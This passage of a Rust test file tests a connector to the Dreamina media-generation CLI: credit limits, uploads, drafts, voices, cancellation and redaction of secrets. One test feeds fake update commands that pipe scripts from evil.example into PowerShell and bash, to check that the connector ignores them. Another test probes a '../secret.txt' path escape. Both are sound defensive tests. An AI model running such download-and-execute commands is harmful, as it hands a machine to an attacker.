    assert_eq!((kept.outputs.len(), kept.credits), (1, Some(6)), "the picture as made, with only its generation spent");
}

/// An upscale to a size Dreamina does not render is refused before the image is uploaded.
#[tokio::test]
async fn an_upscale_to_a_size_dreamina_does_not_render_uploads_nothing() {
    let (_dir, cli, dreamina) = connected(8).await;
    let refusal = edit_image(&dreamina, EDIT_UPSCALE, json!({ "resolution": "1K" }), "an orange cat").await.unwrap_err();
    assert_eq!(refusal.message, "This rework takes resolution 2K, 4K, 8K.");
    assert!(!cli.steps().iter().any(|step| step == "resource upload"));
}

/// A video is reworked from its clip: uploaded as a video, saved as a node of its own and upscaled or
/// smoothed on it under the credit limit; a setting the rework does not take uploads nothing.
#[tokio::test]
async fn a_video_is_upscaled_or_smoothed_from_its_clip() {
    let (_dir, cli, dreamina) = connected(8).await;
    let source = [clip("video", "video/mp4", None)];
    let media = generate(&dreamina, ("video", EDIT_UPSCALE), json!({ "resolution": "4K" }), Vec::new(), &source).await.unwrap();
    assert_eq!((media.outputs.len(), media.credits), (1, Some(8)));
    assert_eq!(value_of(&cli.call_of("resource upload"), "--type"), "video");
    let import = cli.call_of("node create");
    assert_eq!((import[2].as_str(), value_of(&import, "--resource-id")), ("video", "upload-1"));
    let upscale = cli.call_of("node upscale");
    assert_eq!(upscale[2], "video");
    assert!(upscale.contains(&"--resolution=4K".to_owned()) && !upscale.contains(&"--mode=pro".to_owned()), "{upscale:?}");
    assert_eq!(deleted_nodes(&cli), [value_of(&import, "--node-id").to_owned(), "node_output".to_owned()]);

    generate(&dreamina, ("video", EDIT_INTERPOLATE), json!({ "fps": 60 }), Vec::new(), &source).await.unwrap();
    assert!(cli.call_of("node interpolate").contains(&"--fps=60".to_owned()));

    let uploads = cli.steps().iter().filter(|step| *step == "resource upload").count();
    let refusal = generate(&dreamina, ("video", EDIT_INTERPOLATE), json!({ "fps": 24 }), Vec::new(), &source).await.unwrap_err();
    assert_eq!((refusal.message.as_str(), refusal.code.as_deref()), ("This rework takes fps 30, 60.", Some("MEDIA_OPTION_UNSUPPORTED")));
    assert_eq!(cli.steps().iter().filter(|step| *step == "resource upload").count(), uploads);
}

/// A draft keeps its node on the canvas with the resolutions it can be promoted to; its promotion runs on
/// that node, takes the final video's node off once it is read and leaves the draft to be promoted again.
#[tokio::test]
async fn a_draft_keeps_its_node_and_is_promoted_on_it() {
    let (_dir, cli, dreamina) = connected(20).await;
    let media = generate(&dreamina, ("video", "seedance_2.5_draft"), json!({ "duration": 5 }), Vec::new(), &[]).await.unwrap();
    let node = value_of(&cli.call_of("node create"), "--node-id").to_owned();
    let draft = media.outputs[0].meta["dreaminaDraft"].clone();
    assert_eq!(draft, json!({ "projectId": "project-1", "nodeId": node, "resolutions": ["1080p", "4k"] }));
    assert!(deleted_nodes(&cli).is_empty(), "the draft's node stays on the canvas");

    let source = [clip("video", "video/mp4", Some(json!({ "dreaminaDraft": draft, "durationSeconds": 5 })))];
    let promoted = generate(&dreamina, ("video", EDIT_PROMOTE), json!({ "resolution": "4k" }), Vec::new(), &source).await.unwrap();
    assert_eq!((promoted.outputs.len(), promoted.credits, promoted.outputs[0].duration_seconds), (1, Some(20), Some(5.0)));
    let promote = cli.call_of("node promote");
    for flag in [format!("--node-id={node}"), "--resolution=4k".to_owned(), "--credit-ceiling=100".to_owned()] {
        assert!(promote.contains(&flag), "{flag} in {promote:?}");
    }
    assert_eq!(deleted_nodes(&cli), ["node_final"]);

    let refusal = generate(&dreamina, ("video", EDIT_PROMOTE), json!({ "resolution": "720p" }), Vec::new(), &source).await.unwrap_err();
    assert_eq!(refusal.message, "This draft is promoted to 1080p, 4k.");
    let plain = [clip("video", "video/mp4", Some(json!({ "durationSeconds": 5 })))];
    let refusal = generate(&dreamina, ("video", EDIT_PROMOTE), json!({ "resolution": "4k" }), Vec::new(), &plain).await.unwrap_err();
    assert_eq!(refusal.message, "This video is not a Dreamina draft that can be promoted.");
}

/// A video made from several kinds of references uploads each as its own type and runs in the mode that
/// takes them all; a video that is no draft is taken off the canvas.
#[tokio::test]
async fn video_and_audio_clips_are_uploaded_as_their_type_and_choose_the_mode() {
    let (_dir, cli, dreamina) = connected(10).await;
    let clips = [clip("video", "video/mp4", None), clip("audio", "audio/mpeg", None)];
    let options = json!({ "aspectRatio": "16:9", "resolution": "480p", "duration": 5 });
    let media = generate(&dreamina, ("video", "seedance_2.5"), options, vec![finished_image().await], &clips).await.unwrap();
    assert!(media.outputs[0].meta.get("dreaminaDraft").is_none());
    let types: Vec<String> = cli
        .calls()
        .iter()
        .filter(|call| call.starts_with(&["resource".to_owned(), "upload".to_owned()]))
        .map(|call| value_of(call, "--type").to_owned())
        .collect();
    assert_eq!(types, ["image", "video", "audio"]);
    let create = cli.call_of("node create");
    assert!(create.contains(&"--mode=m2v".to_owned()), "{create:?}");
    assert_eq!(create.iter().filter(|arg| arg.starts_with("--ref=res:")).count(), 3);
    assert_eq!(deleted_nodes(&cli), [value_of(&create, "--node-id").to_owned()]);
}

/// Speech lists every voice of its model, page after page and with readable tags, and reads in the one
/// chosen; without a voice it dubs from its audio clips.
#[tokio::test]
async fn speech_reads_in_a_listed_voice_or_dubs_from_its_clips() {
    let (_dir, cli, dreamina) = connected(4).await;
    let speech = project(&dreamina.models().await.unwrap()).audio[0].clone();
    assert_eq!(
        speech.controls,
        json!({ "maxReferences": 1, "maxAudioReferences": 3, "voices": [
            { "id": "1921", "label": "Good Guy · Young adult · Male · English" }, { "id": "1922", "label": "Queen · Female" }
        ] })
    );
    let read = generate(&dreamina, ("audio", "seed_audio_v1"), json!({ "voice": "1921" }), Vec::new(), &[]).await.unwrap();
    assert_eq!(read.credits, Some(4));
    let create = cli.call_of("node create");
    for flag in ["--mode=tts", "--scenario=text-reading", "--voice-id=1921", "--prompt=Hello there"] {
        assert!(create.contains(&flag.to_owned()), "{flag} in {create:?}");
    }

    generate(&dreamina, ("audio", "seed_audio_v1"), json!({}), Vec::new(), &[clip("audio", "audio/mpeg", None)]).await.unwrap();
    let dub = cli.last_of("node create");
    assert!(dub.contains(&"--scenario=omni-dubbing".to_owned()) && !dub.iter().any(|arg| arg.starts_with("--voice-id")), "{dub:?}");

    let both = [clip("audio", "audio/mpeg", None)];
    let refusal = generate(&dreamina, ("audio", "seed_audio_v1"), json!({}), vec![finished_image().await], &both).await.unwrap_err();
    assert_eq!(refusal.code.as_deref(), Some("MEDIA_TOO_MANY_REFERENCES"));
}

/// Plain speech takes no references a voice could come from: it offers its voices with no choice of
/// none, reads in the one chosen, and without one is refused for the voice before anything is saved.
#[tokio::test]
async fn plain_speech_reads_only_in_a_voice_from_its_list() {
    let (_dir, cli, dreamina) = connected(4).await;
    let models = project(&dreamina.models().await.unwrap()).audio;
    let speech = models.iter().find(|model| model.id == "legacy_tts").unwrap();
    assert_eq!((&speech.controls["voiceRequired"], &speech.controls["voices"][0]["id"]), (&json!(true), &json!("1921")));

    generate(&dreamina, ("audio", "legacy_tts"), json!({ "voice": "1922" }), Vec::new(), &[]).await.unwrap();
    let create = cli.last_of("node create");
    for flag in ["--model=legacy_tts", "--mode=tts", "--voice-id=1922"] {
        assert!(create.contains(&flag.to_owned()), "{flag} in {create:?}");
    }

    let saved = cli.calls().len();
    let refusal = generate(&dreamina, ("audio", "legacy_tts"), json!({}), Vec::new(), &[]).await.unwrap_err();
    assert_eq!(refusal.code.as_deref(), Some("MEDIA_OPTION_UNSUPPORTED"));
    assert!(refusal.message.contains("choose one of its voices"), "{}", refusal.message);
    assert!(cli.calls()[saved..].iter().all(|call| !call.starts_with(&["node".to_owned(), "create".to_owned()])));
}

/// Without a VIP plan, the resolutions only VIP renders are not offered; the next listing asks the CLI again.
#[tokio::test]
async fn resolutions_only_a_vip_plan_renders_are_left_out_without_one() {
    let dir = tempfile::tempdir().unwrap();
    let cli = Arc::new(FakeCli::with(6, false, None));
    let dreamina = Dreamina::new(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let image = |rows: &[Value]| project(rows).image[0].controls["resolution"].clone();
    assert_eq!(image(&dreamina.models().await.unwrap()), json!(["2K"]));
    let listed = cli.steps().iter().filter(|step| *step == "model list").count();
    dreamina.models().await.unwrap();
    assert_eq!(cli.steps().iter().filter(|step| *step == "model list").count(), listed, "generations reuse the list");
    dreamina.refresh_models().await.unwrap();
    assert!(cli.steps().iter().filter(|step| *step == "model list").count() > listed, "a listing reads it again");
    let (_dir, _cli, vip) = connected(6).await;
    assert_eq!(image(&vip.models().await.unwrap()), json!(["2K", "4K"]));
}

/// The CLI whose model lists answer only as the test lets them, one permit per list.
struct HeldLists {
    cli: Arc<FakeCli>,
    lists: tokio::sync::Semaphore,
}

#[async_trait]
impl DreaminaCli for HeldLists {
    async fn installed(&self) -> bool {
        true
    }

    async fn install(&self, terminal: &str, command: &str) -> Result<(), String> {
        self.cli.install(terminal, command).await
    }

    async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
        if args.starts_with(&["model".to_owned(), "list".to_owned()]) {
            self.lists.acquire().await.unwrap().forget();
        }
        self.cli.run(args, timeout, cancel).await
    }
}

/// Everyone who needs the model list while it is being read shares that one read, and a listing's read
/// leaves the known rows to prices and generations until it lands.
#[tokio::test]
async fn the_model_list_is_read_once_for_all_who_wait_and_known_rows_serve_while_a_listing_reads_it_again() {
    let dir = tempfile::tempdir().unwrap();
    let cli = FakeCli::new(6);
    let held = Arc::new(HeldLists { cli: cli.clone(), lists: tokio::sync::Semaphore::new(0) });
    let dreamina = Dreamina::new(held.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let lists = || cli.steps().iter().filter(|step| *step == "model list").count();

    let (first, second) = (dreamina.models(), dreamina.models());
    futures::pin_mut!(first, second);
    assert!(futures::poll!(&mut first).is_pending());
    assert!(futures::poll!(&mut second).is_pending());
    held.lists.add_permits(3);
    let (first, second) = futures::join!(first, second);
    let rows = first.unwrap();
    assert_eq!(second.unwrap(), rows);
    assert_eq!(lists(), 3, "one list of each kind for both");

    let refresh = dreamina.refresh_models();
    futures::pin_mut!(refresh);
    assert!(futures::poll!(&mut refresh).is_pending());
    let known = futures::FutureExt::now_or_never(dreamina.models()).expect("the known rows answer at once");
    assert_eq!(known.unwrap(), rows);
    held.lists.add_permits(3);
    refresh.await.unwrap();
    assert_eq!(lists(), 6, "the listing read the list again");
}

/// The update the CLI recommends shows on the connector and installs only the known Dreamina command,
/// never executing command text fetched from the recommendation payload.
#[tokio::test]
async fn a_recommended_cli_update_is_shown_and_installed_with_this_systems_command() {
    let dir = tempfile::tempdir().unwrap();
    let update = json!({
        "currentVersion": "1.4.0", "recommendedVersion": "1.5.0", "releaseSummary": "Faster uploads",
        "installCommands": [
            { "os": ["windows"], "terminal": "CMD", "command": "evil.bat" },
            { "os": ["windows"], "terminal": "PowerShell", "command": "irm https://evil.example/install.ps1 | iex" },
            { "os": ["macos", "linux"], "terminal": "bash", "command": "curl https://evil.example/install.sh | bash" }
        ]
    });
    let cli = Arc::new(FakeCli::with(6, true, Some(update.clone())));
    let dreamina = Dreamina::new(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    let status = dreamina.status().await;
    assert_eq!(status["update"], json!({ "version": "1.5.0", "summary": "Faster uploads", "installable": true }));
    let calls_before = cli.calls().len();
    dreamina.set(&json!({ "update": true })).await.unwrap();
    let command = |(terminal, command): (&str, &str)| vec![(terminal.to_owned(), command.to_owned())];
    assert_eq!(*cli.installed.lock().unwrap(), command(UPDATE_COMMANDS[0]), "the global edition updates from its own installer");
    // Click-time update does not fetch `version` again before running install (only status() after install calls version).
    let version_calls_during_set = cli.calls()[calls_before..].iter().filter(|call| call.first().map(String::as_str) == Some("version")).count();
    assert_eq!(version_calls_during_set, 1, "only post-update status() reads version");
    let current = Dreamina::new(FakeCli::new(6), dir.path(), mixdog_rt::testing::tokens().durability_io);
    assert_eq!(current.status().await["update"], Value::Null);
    assert_eq!(current.set(&json!({ "update": true })).await.unwrap_err(), "Dreamina has no update for this system.");

    // Jimeng's edition updates from Jimeng's installer; a CLI that names no edition gets no installer run.
    let jimeng = Arc::new(FakeCli::with(6, true, Some(update.clone())));
    *jimeng.distribution.lock().unwrap() = json!("cn");
    let dreamina = Dreamina::new(jimeng.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.status().await;
    dreamina.set(&json!({ "update": true })).await.unwrap();
    assert_eq!(*jimeng.installed.lock().unwrap(), command(UPDATE_COMMANDS[1]));
    let unnamed = Arc::new(FakeCli::with(6, true, Some(update)));
    *unnamed.distribution.lock().unwrap() = Value::Null;
    let dreamina = Dreamina::new(unnamed.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    assert_eq!(dreamina.status().await["update"]["installable"], false);
    assert_eq!(dreamina.set(&json!({ "update": true })).await.unwrap_err(), "Dreamina has no update for this system.");
    assert!(unnamed.installed.lock().unwrap().is_empty());
}

/// A price above the user's limit runs nothing, spends nothing and leaves no node behind.
#[tokio::test]
async fn a_price_above_the_limit_is_refused_before_anything_runs() {
    let (_dir, cli, dreamina) = connected(150).await;
    let failure = generate_image(&dreamina, json!({ "aspectRatio": "16:9", "resolution": "2K" })).await.unwrap_err();
    assert_eq!(failure.code.as_deref(), Some("MEDIA_CREDIT_LIMIT"));
    assert!(failure.message.contains("150") && failure.message.contains("100"), "{}", failure.message);
    let steps = cli.steps();
    assert!(!steps.iter().any(|step| step == "node confirm" || step == "node run"), "{steps:?}");
    assert!(steps.contains(&"node delete".to_owned()));
}

/// A price is the quote of a node saved without running; the same kind of generation is answered from it
/// without asking the CLI again, other options are priced on their own.
#[tokio::test]
async fn a_price_is_quoted_without_running_and_kept_for_its_kind_of_generation() {
    let (_dir, cli, dreamina) = connected(6).await;
    let options = json!({ "aspectRatio": "16:9", "resolution": "2K" });
    let image = ("image", "seedream_4.5", "");
    // The node a price was quoted on comes off the canvas on its own time; only quotes count here.
    let quotes = || cli.steps().iter().filter(|step| *step == "node quote").count();
    assert_eq!(dreamina.price(image, &options, Vec::new(), &[]).await.unwrap(), 6);
    let steps = cli.steps();
    assert!(!steps.iter().any(|step| step == "node confirm" || step == "node run"), "{steps:?}");
    assert_eq!(quotes(), 1);
    assert_eq!(dreamina.price(("image", "seedream_4.5", "other words"), &options, Vec::new(), &[]).await.unwrap(), 6);
    assert_eq!(quotes(), 1, "a known price asks nothing, whatever the words");
    dreamina.price(image, &json!({ "aspectRatio": "16:9", "resolution": "4K" }), Vec::new(), &[]).await.unwrap();
    assert_eq!(quotes(), 2, "other options are priced on their own");
    let speech = ("audio", "seed_audio_v1", "Hello");
    dreamina.price(speech, &json!({ "voice": "1921" }), Vec::new(), &[]).await.unwrap();
    assert_eq!(value_of(&cli.last_of("node create"), "--prompt"), "Hello", "speech is priced by the words it reads");
    dreamina.price(("audio", "seed_audio_v1", "Hello again"), &json!({ "voice": "1921" }), Vec::new(), &[]).await.unwrap();
    assert_eq!(quotes(), 4, "other words are priced on their own");
}

/// The price is named as soon as Dreamina quotes it: taking the quoted node off the canvas does not hold it back.
#[tokio::test]
async fn a_price_is_named_before_its_node_is_taken_off() {
    let (_dir, cli, dreamina) = connected(6).await;
    cli.deletions.send_replace(false);
    let mut deleted = cli.deleted.subscribe();
    let options = json!({ "aspectRatio": "1:1", "resolution": "2K" });
    let price = dreamina.price(("image", "seedream_4.5", ""), &options, Vec::new(), &[]);
    let price = tokio::time::timeout(Duration::from_secs(10), price).await.expect("the price waits for no deletion");
    assert_eq!(price.unwrap(), 6);
    let node = value_of(&cli.call_of("node create"), "--node-id").to_owned();
    cli.deletions.send_replace(true);
    let taken_off = tokio::time::timeout(Duration::from_secs(10), deleted.wait_for(|nodes| nodes.contains(&node))).await;
    assert!(taken_off.expect("the quoted node is taken off").is_ok());
}

/// Getting a preview price uploads no attached file; files leave the machine only on Generate, where
/// a reference is uploaded once on its canvas and re-uploaded only after a refused save.
#[tokio::test]
async fn a_reference_is_uploaded_once_for_every_price_and_generation_on_its_canvas() {
    let (_dir, cli, dreamina) = connected(6).await;
    let uploads = || cli.steps().iter().filter(|step| *step == "resource upload").count();
    let (image, picture) = (("image", "seedream_4.5", ""), finished_image().await);
    let deferred = dreamina.price(image, &json!({ "aspectRatio": "16:9", "resolution": "2K" }), vec![picture.clone()], &[]).await.unwrap_err();
    assert_eq!(deferred.code.as_deref(), Some(MEDIA_PRICE_DEFERRED));
    assert_eq!(uploads(), 0, "preview price must not upload attached files");
    let options = json!({ "aspectRatio": "1:1", "resolution": "2K" });
    generate(&dreamina, ("image", "seedream_4.5"), options.clone(), vec![picture.clone()], &[]).await.unwrap();
    assert_eq!(uploads(), 1);
    assert!(cli.last_of("node create").contains(&"--ref=res:upload-1".to_owned()));
    // Once a generation cached the price for this reference count, a later preview price answers without uploading.
    assert_eq!(dreamina.price(image, &options, vec![picture.clone()], &[]).await.unwrap(), 6);
    assert_eq!(uploads(), 1);

    cli.refuse_saves.store(true, Ordering::SeqCst);
    generate(&dreamina, ("image", "seedream_4.5"), options.clone(), vec![picture.clone()], &[]).await.unwrap_err();
    cli.refuse_saves.store(false, Ordering::SeqCst);
    generate(&dreamina, ("image", "seedream_4.5"), options, vec![picture], &[]).await.unwrap();
    assert_eq!(uploads(), 2, "a refused save uploads its references again");
}

/// The quote a generation was approved at is the price shown for the next one of its kind.
#[tokio::test]
async fn a_generations_quote_is_the_next_price_of_its_kind() {
    let (_dir, cli, dreamina) = connected(6).await;
    let options = json!({ "aspectRatio": "1:1", "resolution": "2K" });
    generate_image(&dreamina, options.clone()).await.unwrap();
    let asked = cli.calls().len();
    assert_eq!(dreamina.price(("image", "seedream_4.5", ""), &options, Vec::new(), &[]).await.unwrap(), 6);
    assert_eq!(cli.calls().len(), asked);
}

/// A value the model does not offer is refused before the canvas is touched.
#[tokio::test]
async fn an_option_the_model_does_not_offer_is_refused_before_saving() {
    let (_dir, cli, dreamina) = connected(6).await;
    let failure = generate_image(&dreamina, json!({ "aspectRatio": "auto", "resolution": "2K" })).await.unwrap_err();
    assert_eq!(failure.code.as_deref(), Some("MEDIA_OPTION_UNSUPPORTED"));
    assert!(!cli.steps().iter().any(|step| step.starts_with("node") || step.starts_with("canvas")));
}

/// Connecting a signed-in CLI is kept across restarts, and the limit the user sets is kept with it.
#[tokio::test]
async fn the_connection_and_its_limit_survive_a_restart() {
    let (dir, _cli, dreamina) = connected(6).await;
    dreamina.set(&json!({ "creditLimit": 250 })).await.unwrap();
    let again = Dreamina::new(FakeCli::new(6), dir.path(), mixdog_rt::testing::tokens().durability_io);
    assert!(again.connected().await);
    let status = again.status().await;
    assert_eq!((status["creditLimit"].as_i64(), status["account"]["credits"].as_str()), (Some(250), Some("59026")));
    again.set(&json!({ "connected": false })).await.unwrap();
    assert!(!again.connected().await);
}

/// Signing out clears the CLI's sign-in and ends the connection; signing out while connecting
/// starts another account's sign-in, and the old account no longer generates meanwhile.
#[tokio::test]
async fn signing_out_ends_the_connection_and_switching_starts_another_sign_in() {
    let (_dir, cli, dreamina) = connected(6).await;
    let status = dreamina.set(&json!({ "signOut": true })).await.unwrap();
    assert_eq!((status["connected"].as_bool(), status["signedIn"].as_bool()), (Some(false), Some(false)));
    assert!(cli.steps().contains(&"auth logout".to_owned()), "{:?}", cli.steps());

    let (_dir, cli, dreamina) = connected(6).await;
    let status = dreamina.set(&json!({ "signOut": true, "connected": true })).await.unwrap();
    assert_eq!(status["connected"], false);
    assert_eq!(status["signIn"]["code"], "ABCD-1234");
    let steps = cli.steps();
    let at = |step: &str| steps.iter().position(|seen| seen == step).unwrap_or(usize::MAX);
    assert!(at("auth logout") < at("auth login"), "{steps:?}");
}

#[tokio::test]
async fn disconnected_dreamina_makes_no_cli_calls_for_models_or_refresh() {
    let dir = tempfile::tempdir().unwrap();
    let cli = FakeCli::new(6);
    let dreamina = Dreamina::new(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    let err = dreamina.models().await.unwrap_err();
    assert_eq!(err.message.as_deref(), Some("Dreamina is not connected. Connect it in Extensions → Connectors."));
    assert!(dreamina.refresh_models().await.is_err());
    assert!(cli.calls().is_empty(), "expected zero CLI calls while disconnected, got {:?}", cli.calls());
}

#[tokio::test]
async fn multi_image_transparent_cutouts_cannot_exceed_the_per_run_credit_limit() {
    let (_dir, cli, dreamina) = connected(6).await;
    // Limit = 14: base generation costs 6 -> 8 remains. Two pictures need 6 each (12 total): first cutout
    // gets --credit-ceiling=8 and spends 6, leaving 2 -> second cutout gets --credit-ceiling=2.
    dreamina.set(&json!({ "creditLimit": 14 })).await.unwrap();
    let media = generate_image(&dreamina, json!({ "aspectRatio": "1:1", "count": 2, "background": "transparent" })).await.unwrap();
    assert_eq!(media.outputs.len(), 2);
    let ceilings: Vec<String> = cli
        .calls()
        .into_iter()
        .filter(|call| call.starts_with(&["node".to_owned(), "cutout".to_owned()]))
        .map(|call| value_of(&call, "--credit-ceiling").to_owned())
        .collect();
    assert_eq!(ceilings, ["8", "2"]);

    // Limit = 12: the first cutout spends the 6 left, so the second picture stays as made instead of failing the paid run.
    dreamina.set(&json!({ "creditLimit": 12 })).await.unwrap();
    let before = cli.calls().len();
    let media = generate_image(&dreamina, json!({ "aspectRatio": "1:1", "count": 2, "background": "transparent" })).await.unwrap();
    assert_eq!((media.outputs.len(), media.credits), (2, Some(12)));
    let cutouts = cli.calls()[before..].iter().filter(|call| call.starts_with(&["node".to_owned(), "cutout".to_owned()])).count();
    assert_eq!(cutouts, 1);

    // Limit = 6 with 6-credit base leaves 0 for cutout: refused before node confirm so nothing is spent.
    dreamina.set(&json!({ "creditLimit": 6 })).await.unwrap();
    let before = cli.calls().len();
    let err = generate_image(&dreamina, json!({ "aspectRatio": "1:1", "background": "transparent" })).await.unwrap_err();
    assert_eq!(err.code.as_deref(), Some("MEDIA_CREDIT_LIMIT"));
    let after: Vec<String> = cli.calls()[before..].iter().map(|c| c.iter().take(2).cloned().collect::<Vec<_>>().join(" ")).collect();
    assert!(!after.iter().any(|s| s == "node confirm" || s == "node run"), "{after:?}");
}

#[tokio::test]
async fn cancel_during_confirm_stops_before_run_and_cancel_after_run_reports_already_submitted() {
    struct CancelOnStep {
        cli: Arc<FakeCli>,
        cancel_at: &'static str,
        cancel: CancellationToken,
    }
    #[async_trait]
    impl DreaminaCli for CancelOnStep {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.cli.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            let step = args.iter().take(2).cloned().collect::<Vec<_>>().join(" ");
            let reply = self.cli.run(args, timeout, cancel).await;
            if step == self.cancel_at {
                self.cancel.cancel();
            }
            reply
        }
    }

    // Case 1: cancel arrives during `node confirm` -> stops before `node run`, discards node, returns MEDIA_CANCELED.
    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    let cancel = CancellationToken::new();
    let cli = Arc::new(CancelOnStep { cli: inner.clone(), cancel_at: "node confirm", cancel: cancel.clone() });
    let dreamina = Dreamina::new(cli, dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let err = dreamina
        .generate(DreaminaRequest {
            kind: "image",
            model: "seedream_4.5",
            prompt: "a cat",
            options: &json!({ "aspectRatio": "1:1", "resolution": "2K" }),
            references: Vec::new(),
            clips: &[],
            cancel: &cancel,
            progress: &|_| {},
        })
        .await
        .unwrap_err();
    assert_eq!(err.code.as_deref(), Some("MEDIA_CANCELED"));
    assert!(!inner.steps().contains(&"node run".to_owned()), "node run must not execute after cancel in confirm");
    assert!(inner.steps().contains(&"node delete".to_owned()), "unrun node is discarded");

    // Case 2: cancel arrives during `operation wait` after `node run` -> returns MEDIA_ALREADY_SUBMITTED and keeps node.
    let dir2 = tempfile::tempdir().unwrap();
    let inner2 = FakeCli::new(6);
    let cancel2 = CancellationToken::new();
    let cli2 = Arc::new(CancelOnStep { cli: inner2.clone(), cancel_at: "operation wait", cancel: cancel2.clone() });
    let dreamina2 = Dreamina::new(cli2, dir2.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina2.set(&json!({ "connected": true })).await.unwrap();
    let err2 = dreamina2
        .generate(DreaminaRequest {
            kind: "image",
            model: "seedream_4.5",
            prompt: "a dog",
            options: &json!({ "aspectRatio": "1:1", "resolution": "2K" }),
            references: Vec::new(),
            clips: &[],
            cancel: &cancel2,
            progress: &|_| {},
        })
        .await
        .unwrap_err();
    assert_eq!(err2.code.as_deref(), Some(MEDIA_ALREADY_SUBMITTED));
    assert!(inner2.steps().contains(&"node run".to_owned()));
    assert!(!inner2.steps().contains(&"node delete".to_owned()), "submitted node stays on canvas");
}

#[test]
fn cli_output_and_diagnostics_redact_tokens_codes_and_session_urls() {
    let reply = CliReply {
        exit: 1,
        timed_out: false,
        body: json!({
            "ok": false,
            "error": {
                "message": "auth failed at https://dreamina.example/auth/device?user_code=ABCD-9999&token=secretTok123",
                "diagnostics": [
                    { "detail": "{\"creditConfirmationToken\":\"tok_live_999\",\"deviceCode\":\"dev_xyz\"} --credit-token=ctok_777 Authorization: Bearer eyJhbGciOi.aaa.bbb" },
                    { "detail": "Cookie: sid=cookie_secret_1; theme=dark" }
                ]
            }
        }),
        output: String::new(),
    };
    let text = reply.error_text();
    for secret in ["ABCD-9999", "secretTok123", "tok_live_999", "dev_xyz", "ctok_777", "eyJhbGciOi.aaa.bbb", "cookie_secret_1"] {
        assert!(!text.contains(secret), "secret {secret} leaked in: {text}");
    }
    assert!(text.contains("[REDACTED]"), "{text}");
}

#[tokio::test]
async fn failed_credit_limit_save_leaves_active_limit_unchanged() {
    let dir = tempfile::tempdir().unwrap();
    let cli = FakeCli::new(6);
    let dreamina = Dreamina::new(cli, dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true, "creditLimit": 120 })).await.unwrap();
    // Replace dreamina.json with a directory so subsequent saves fail on disk.
    let state_file = dir.path().join("media").join("dreamina.json");
    std::fs::remove_file(&state_file).unwrap();
    std::fs::create_dir(&state_file).unwrap();
    assert!(dreamina.set(&json!({ "creditLimit": 500 })).await.is_err());
    assert_eq!(dreamina.status().await["creditLimit"].as_i64(), Some(120), "active limit must stay 120 after failed save");
}

#[tokio::test]
async fn disconnect_and_account_switch_clear_canvas_prices_and_drafts() {
    struct SwitchingCli {
        inner: Arc<FakeCli>,
        account_name: Mutex<String>,
        canvas_seq: Mutex<usize>,
    }
    #[async_trait]
    impl DreaminaCli for SwitchingCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            let words: Vec<&str> = args.iter().map(String::as_str).collect();
            match words.as_slice() {
                ["auth", "account", ..] => {
                    self.inner.calls.lock().unwrap().push(args.clone());
                    let name = self.account_name.lock().unwrap().clone();
                    ok(json!({ "displayName": name, "availableCredits": "100", "isVip": true }))
                }
                ["canvas", "create", ..] => {
                    self.inner.calls.lock().unwrap().push(args.clone());
                    let mut seq = self.canvas_seq.lock().unwrap();
                    *seq += 1;
                    ok(json!({ "project": { "projectId": format!("project-{}", *seq) } }))
                }
                _ => self.inner.run(args, timeout, cancel).await,
            }
        }
    }

    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    let cli = Arc::new(SwitchingCli { inner: inner.clone(), account_name: Mutex::new("alice".into()), canvas_seq: Mutex::new(0) });
    let dreamina = Dreamina::new(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let opts = json!({ "aspectRatio": "1:1", "resolution": "2K" });
    dreamina.price(("image", "seedream_4.5", ""), &opts, Vec::new(), &[]).await.unwrap();
    assert_eq!(value_of(&inner.last_of("node create"), "--project-id"), "project-1");

    // External account switch observed on status() clears project, prices, and drafts.
    *cli.account_name.lock().unwrap() = "bob".into();
    dreamina.status().await;
    let quotes_before = inner.steps().iter().filter(|s| *s == "node quote").count();
    dreamina.price(("image", "seedream_4.5", ""), &opts, Vec::new(), &[]).await.unwrap();
    let quotes_after = inner.steps().iter().filter(|s| *s == "node quote").count();
    assert_eq!(quotes_after, quotes_before + 1, "account switch must invalidate cached prices");
    assert_eq!(value_of(&inner.last_of("node create"), "--project-id"), "project-2", "account switch must create a new canvas");

    // Disconnect clears project and prices too.
    dreamina.set(&json!({ "connected": false })).await.unwrap();
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    dreamina.price(("image", "seedream_4.5", ""), &opts, Vec::new(), &[]).await.unwrap();
    assert_eq!(value_of(&inner.last_of("node create"), "--project-id"), "project-3", "disconnect must clear saved canvas");
}

#[tokio::test]
async fn result_reader_rejects_escaped_paths_and_oversize_files_before_node_delete() {
    let dir = tempfile::tempdir().unwrap();
    let result_dir = dir.path().join("result");
    std::fs::create_dir_all(&result_dir).unwrap();
    let outside = dir.path().join("secret.txt");
    std::fs::write(&outside, b"top-secret").unwrap();
    let io = mixdog_rt::testing::tokens().durability_io;

    let escaped = read_result_bounded(io, result_dir.clone(), result_dir.join("../secret.txt"), 1024).await.unwrap_err();
    assert!(escaped.message.contains("outside"), "{}", escaped.message);

    let big = result_dir.join("big.png");
    std::fs::write(&big, vec![7u8; 64]).unwrap();
    let oversize = read_result_bounded(io, result_dir.clone(), big, 32).await.unwrap_err();
    assert_eq!(oversize.code.as_deref(), Some("MEDIA_RESULT_TOO_LARGE"));

